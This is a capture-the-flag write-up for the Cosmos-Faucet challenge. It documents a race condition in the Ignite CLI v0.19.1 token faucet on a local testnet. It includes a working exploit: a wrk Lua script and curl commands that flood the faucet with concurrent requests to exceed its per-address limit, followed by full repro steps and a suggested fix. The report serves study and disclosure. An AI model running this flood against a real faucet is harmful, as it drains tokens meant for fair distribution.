# Cosmos-Faucet - CTF Write-up Report

Candidate: Ali Ashar  
Scope: Cosmos-Faucet Challenge  
Organizer: Matt Wing (CertiK)  
Date: August 20, 2025

## 1. Executive Summary

The Cosmos-Faucet CTF challenge aimed to increase Bob's token balance above 512token (500 initial + >12 from the faucet) by exploiting the faucet to dispense beyond the 12token coins_max limit. I identified a race condition vulnerability in the faucet's dispensed tracking map (Ignite CLI v0.19.1), allowing multiple concurrent requests to bypass the limit. Using the wrk tool, I achieved three successful attempts, exceeding the limit. However, because Bob is both the faucet and receiver, each dispensation is a self-transfer, resulting in no net balance increase (~500token). This makes the stated goal of increasing Bob's balance unachievable with the given configuration, though the race condition was successfully exploited to a higher sequence.

## 2. Environment & Setup

- Repo: Ignite CLI @v0.19.1 (https://github.com/ignite/cli/, branch v0.19.1)
- Chain: Local testnet (via starport chain serve)
- Bob's Address: cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5

Config File (config.yml):
```yaml
accounts:
  - name: alice
    coins: ["0token", "200000000stake"]
  - name: bob
    coins: ["500token", "100000000stake"]
validator:
  name: alice
  staked: "100000000stake"
client:
  openapi:
    path: "docs/static/openapi.yml"
  vuex:
    path: "vue/src/store"
faucet:
  name: bob
  coins: ["5token", "100000stake"]
  coins_max: ["12token", "100000stake"]
```

Endpoints:
- Faucet RPC: http://127.0.0.1:4500 (POST with {"address": "BOB_ADDRESS"})
- REST RPC: http://127.0.0.1:1317 (e.g., /cosmos/bank/v1beta1/balances/{address}, /cosmos/auth/v1beta1/accounts/{address})

Setup Commands:
```bash
git clone -b v0.19.1 https://github.com/ignite/cli.git
cd cli
make install
starport chain build
starport chain serve --config ../config.yml
```

## 3. Goal Condition

The goal is to increase Bob's token balance above 512token (500 initial + >12 from the faucet) by getting the faucet to dispense more than the 12token coins_max limit, verified via the REST API /cosmos/bank/v1beta1/balances/{address}.

- Normal Behavior: Each POST to the faucet dispenses 5token, with a limit of 2 requests (10token total) due to coins_max: ["12token", "100000stake"].
- Success Criteria: Bob's balance > 512token (e.g., 515token if 15token dispensed), implying >2 successful dispensations.
- Challenge: Bob is both faucet and receiver, so each MsgSend is a self-transfer (net zero balance change, ~500token), making the balance increase unachievable.

## 4. Balance Model

Faucet Operation:
- Dispenses 5token per POST via MsgSend from Bob (faucet) to the specified address (Bob).
- Tracks dispensed amount per address in a map (likely map[address]sdk.Coins).
- Enforces coins_max: ["12token", "100000stake"], rejecting requests after 12token dispensed.

Self-Transfer:
- Each dispensation debits and credits 5token to Bob's account, netting zero (balance ~500token, possibly minus gas fees).
- Invariant: Dispensed ≤ 12token per address; balance = 500token + Σ(dispensed) − Σ(dispensed) = 500token.
- Goal Issue: The self-transfer means balance cannot exceed 500token, conflicting with the goal of >512token.

## 5. Vulnerability: Race Condition in Dispensed Tracking

The faucet (Ignite CLI v0.19.1) uses a concurrency-unsafe Go map for tracking without synchronization, as per a prior bug report (Tendermint/Starport). When multiple requests hit at the same time, they can all slip past the max-limit check before the map updates, resulting in extra payouts.

## 6. Why the Goal Is Not Achievable in Terms of Balance

The configuration sets Bob as both faucet and receiver:

- Self-Transfer Issue: Each MsgSend moves 5token from Bob to Bob, netting zero balance change (500token, possibly minus gas fees).
- Goal Misalignment: The README specifies checking Bob's balance (>512token), but self-transfers prevent any increase. The intent likely means dispensing >12token (tracked by the faucet), achievable via the race condition (e.g., 15token dispensed), but the balance check fails due to the config.
- Achieved Outcome: I dispensed 15token (sequence = 3), exceeding coins_max, but Bob's balance remained 500token, not meeting the balance criterion.

## 7. Exploit Plan

To bypass the 12token limit:
1. Send concurrent POST requests to http://127.0.0.1:4500 with {"address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5"}.
2. Exploit the race condition to achieve >2 dispensations (e.g., 3 = 15token).
3. Check balance (though it won't increase) and sequence (>2) to confirm dispensations.

## 8. Exploit Steps

### Step 1: Setup Chain
```bash
git clone -b v0.19.1 https://github.com/ignite/cli.git
cd cli
make install
starport chain build
starport chain serve --reset-once --config ../config.yml
```

Verified Bob's address and initial sequence:
```bash
curl -s "http://127.0.0.1:1317/cosmos/auth/v1beta1/accounts/cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5" | jq
```
```json
{
  "account": {
    "address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5",
    "sequence": "0"
  }
}
```

### Step 2: Test Single Request
```bash
curl -X POST http://127.0.0.1:4500 -H "Content-Type: application/json" -d '{"address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5"}'
```

Output:
```json
{"transfers":[{"coin":"5token","status":"ok"},{"coin":"100000stake","status":"error","error":"account is about to reach maximum credit allowed per account. it can only receive up to (100000) in total"}]}
```

Sequence increased to 1:
```json
{
  "account": {
    "address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5",
    "sequence": "1"
  }
}
```

### Step 3: Initial Concurrent Attempts (Failed)

Tried Apache Benchmark:
```bash
echo '{"address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5"}' > postdata.txt
ab -n 100 -c 100 -p postdata.txt -T application/json http://127.0.0.1:4500/
```
Result: 98/100 requests failed (nonce conflicts or "max coins exceeded"). Sequence remained 1.

Tried Bash script:
```bash
for i in {1..50}; do
  curl -s -X POST http://127.0.0.1:4500 -H "Content-Type: application/json" -d '{"address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5"}' > output$i.txt &
done
wait
```
Most requests failed (nonce issues or limit enforcement).

### Step 4: Successful Exploit with wrk

Created post.lua:
```lua
wrk.method = "POST"
wrk.body = "{\"address\": \"cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5\"}"
wrk.headers["Content-Type"] = "application/json"
```

Ran:
```bash
wrk -t 10 -c 100 -d 5s -s post.lua http://127.0.0.1:4500
```

Sequence increased to 3:
```json
{
  "account": {
    "address": "cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5",
    "pub_key": {
      "@type": "/cosmos.crypto.secp256k1.PubKey",
      "key": "A7UOIBCpengZBOwNLTmS3TiutmgDgpowJWdCbPxo35PQ"
    },
    "account_number": "1",
    "sequence": "3"
  }
}
```

Balance (unchanged):
```bash
curl -s "http://127.0.0.1:1317/cosmos/bank/v1beta1/balances/cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5" | jq
```
```json
{
  "balances": [
    {"denom": "stake", "amount": "100000000"},
    {"denom": "token", "amount": "500"}
  ],
  "pagination": {"next_key": null, "total": "2"}
}
```

### Step 5: Verify Transactions

```bash
curl -s "http://127.0.0.1:1317/cosmos/tx/v1beta1/txs?events=message.sender='cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5'" | jq
```
Confirmed three MsgSend transactions (each 5token, total 15token dispensed).

## 9. Failed Attempts

- Sequential Requests: Limited to 2 dispensations (10token) due to coins_max.
- Apache Benchmark: High failure rate (98/100) due to nonce conflicts (Bob signing tx) and slow timing.
- Bash Loop: `for i in {1..50}; do curl ... &` had many failures (nonce or limit errors).
- Low Concurrency: `ab -n 50 -c 20` or lower didn't hit the race condition window effectively.

The wrk tool's high-speed concurrency (100 connections, 10 threads) was critical for success.

## 10. Impact

If the faucet wasn’t pointed at itself, this race condition could be abused to drain far more tokens than intended. On a real chain, it could seriously undermine token distribution.

Fix: track dispensed tokens in a thread-safe way (e.g., sync.Map) or persist this logic in chain state with atomic updates.

## 11. Conclusion

The race condition enabled dispensing 15token (sequence = 3), exceeding the 12token limit. However, the self-transfer (Bob as faucet and receiver) prevents a balance increase (>512token), making the stated goal unachievable due to the configuration. The intent likely focuses on dispensed amount, which was achieved. Fixing the faucet requires atomic dispensed tracking.

## 12. Repro Steps

```bash
# Setup
git clone -b v0.19.1 https://github.com/ignite/cli.git
cd cli
make install
starport chain build
starport chain serve --reset-once --config ../config.yml

# Verify initial state
curl -s "http://127.0.0.1:1317/cosmos/auth/v1beta1/accounts/cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5" | jq

# Create post.lua
echo 'wrk.method = "POST"
wrk.body = "{\"address\": \"cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5\"}"
wrk.headers["Content-Type"] = "application/json"' > post.lua

# Exploit
wrk -t 10 -c 100 -d 5s -s post.lua http://127.0.0.1:4500

# Verify
curl -s "http://127.0.0.1:1317/cosmos/auth/v1beta1/accounts/cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5" | jq
curl -s "http://127.0.0.1:1317/cosmos/bank/v1beta1/balances/cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5" | jq
curl -s "http://127.0.0.1:1317/cosmos/tx/v1beta1/txs?events=message.sender='cosmos1ha9vuey9dpy6jus87kl28sknyj6wqyuawtu8e5'" | jq
```

The sequence of 3 confirms >12token dispensed, but the balance remains 500token due to self-transfers, highlighting the configuration's limitation.